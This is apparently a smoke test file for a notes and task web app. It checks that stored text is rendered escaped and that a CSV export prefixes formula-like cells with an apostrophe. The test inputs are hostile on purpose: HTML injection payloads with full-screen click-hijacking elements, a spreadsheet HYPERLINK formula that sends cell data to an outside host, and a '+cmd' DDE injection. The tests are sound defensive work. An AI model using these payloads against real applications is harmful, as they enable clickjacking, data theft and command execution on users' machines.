/* Markup injection through stored data (security review of 2026-12-25): text that another member of a shared space, an
 * imported file or a restored backup can put into a record must reach the page as text. A planted element with a data-act
 * attribute and a full-screen style would turn any click into an action of the writer's choosing (js/core/main.js runs
 * ACT[el.dataset.act] for the clicked element), and a planted <img> or <style> loads from another site without a click.
 *   RIJ-01 page text: a placeholder of the inline renderer inside a link's address or title (an image inside a link) is
 *          not restored inside the attribute (js/notes/editor-core.js inl).
 *   RIJ-02 a work item type's icon, a reaction's key and a task's pomodoro estimate are escaped or read as numbers in list
 *          rows, table cells and the task panel (js/plane/types.js, js/plane/work-items.js, js/tasks/pomodoro-options.js).
 *   RIJ-03 settings read as numbers where they are drawn (weeklyGoal, countdownLast, the custom pomodoro preset).
 *   RIJ-04 the analytics CSV export gives a formula-like name a leading apostrophe (js/plane/home-analytics.js csvOf).
 * Each check fails without its fix. Run: node app/test/render-injection.smoke.js   (ONLY=RIJ-02 runs one) */
"use strict";
const { suite } = require("./smoke-lib.js");
const { T, run } = suite("render-injection smoke");
const EVIL = '<img src=x data-zz=1><a style=position:fixed;inset:0 data-act=zz-evil data-zz=1>x</a>';
/** How many planted elements or attributes the document holds now. */
const planted = () => document.querySelectorAll("[data-zz], [data-act='zz-evil'], [data-act='ACT']").length;

run(async () => {
  await T("RIJ-01", async ({ ev, ok, go }) => {
    const out = await ev(() => AFE._k.inl('[x](https://a.example/![q data-act=ACT data-id=ID style=position:fixed;inset:0 zz](https://e.example/x=))', "view"));
    const r = await ev(h => { const d = document.createElement("div"); d.innerHTML = h; return { acts: d.querySelectorAll("[data-act], [style]").length, a: d.querySelectorAll("a").length }; }, out);
    ok(r.acts === 0, "an image inside a link's address gives the link no attributes of its own: " + out.slice(0, 200));
    const t = await ev(() => { const d = document.createElement("div"); d.innerHTML = AFE._k.inl('[x](https://a.example/y "say ![q data-act=ACT zz](https://e.example/x=)")', "view"); return d.querySelectorAll("[data-act]").length; });
    ok(t === 0, "nor inside a link's title");
    const fine = await ev(() => { const d = document.createElement("div"); d.innerHTML = AFE._k.inl('[a `b` c](https://a.example/p\\_q "t") and ![alt \\* text](https://e.example/i.png)', "view"); const a = d.querySelector("a"), i = d.querySelector("img"); return { href: a && a.getAttribute("href"), code: !!(a && a.querySelector("code")), title: a && a.title, alt: i && i.alt }; });
    ok(fine.href === "https://a.example/p_q" && fine.code && fine.title === "t" && fine.alt === "alt * text", "ordinary links and images still render, escaped characters included " + JSON.stringify(fine));
    const pid = await ev(() => AFP.create({ title: "Doc", body: "para\n\n[x](https://a.example/![q data-act=ACT style=position:fixed;inset:0 zz](https://e.example/x=))\n" }).id);
    await go("page-" + pid);
    ok(await ev(planted) === 0, "the open page holds no planted action");
  }, { lazy: ["editor"] });

  await T("RIJ-02", async ({ p, ev, ok, go }) => {
    const id = await ev(evil => {
      const pr = createProject({ name: "P" }); S.projects[pr.id].itemTypes = [{ id: "x1", name: "Bug", icon: evil, fields: [] }];
      const t = createTask({ title: "Task", projectId: pr.id, status: "next" });
      S.tasks[t.id].typeId = "x1"; S.tasks[t.id].estimatePomos = evil; S.tasks[t.id].reactions = { [evil]: ["x"] };
      return { t: t.id, p: pr.id };
    }, EVIL);
    await go("project-" + id.p); await p.waitForSelector(`[data-id="${id.t}"]`);
    ok(await ev(planted) === 0, "the project list row draws the type icon and the estimate as text");
    await ev(tid => openDrawer(tid), id.t); await p.waitForSelector("#drawer .plw-row, #drawer .tt-dpomo", { state: "attached" });
    ok(await ev(planted) === 0, "the task panel draws the reaction key as text");
    ok(await ev(() => /&lt;img|<img/.test(document.querySelector("#drawer").innerHTML) && !document.querySelector("#drawer img[data-zz]")), "the reaction's text is there, as text");
    await ev(pid => { const pr = S.projects[pid]; pr.view = "table"; go("project-" + pid); renderBody(); }, id.p);
    ok(await ev(planted) === 0, "the table view draws the type cell as text");
  });

  await T("RIJ-03", async ({ ev, ok, go }) => {
    await ev(evil => { S.settings.weeklyGoal = '25"><b data-zz=1>'; S.settings.countdownLast = '25"><b data-zz=1>'; S.settings.pomo = Object.assign({}, S.settings.pomo, { custom: { work: evil, brk: evil } }); }, EVIL);
    for (const r of ["progress", "focus", "pomodoro", "stats"]) { await go(r).catch(() => {}); ok(await ev(planted) === 0, "route " + r + " draws these settings as numbers"); }
  });

  await T("RIJ-04", async ({ ev, ok }) => {
    const csv = await ev(async () => { await Lazy.use("importers"); return PLH.csvOf([["Name", "Count"], ['=HYPERLINK("http://x.example/?"&A2,"open")', 3], ["+cmd|' /c calc'!A1", -2], ["-5 apples", 1], ["plain, name", -7]]); });
    const lines = csv.split("\r\n");
    ok(lines[1].startsWith("\"'=HYPERLINK") && lines[2].startsWith("'+cmd"), "formula-like names get a leading apostrophe: " + JSON.stringify(lines.slice(1, 3)));
    ok(lines[2].endsWith(",-2") && lines[3] === "-5 apples,1" && lines[4] === '"plain, name",-7', "numbers and ordinary names are unchanged");
  });
});
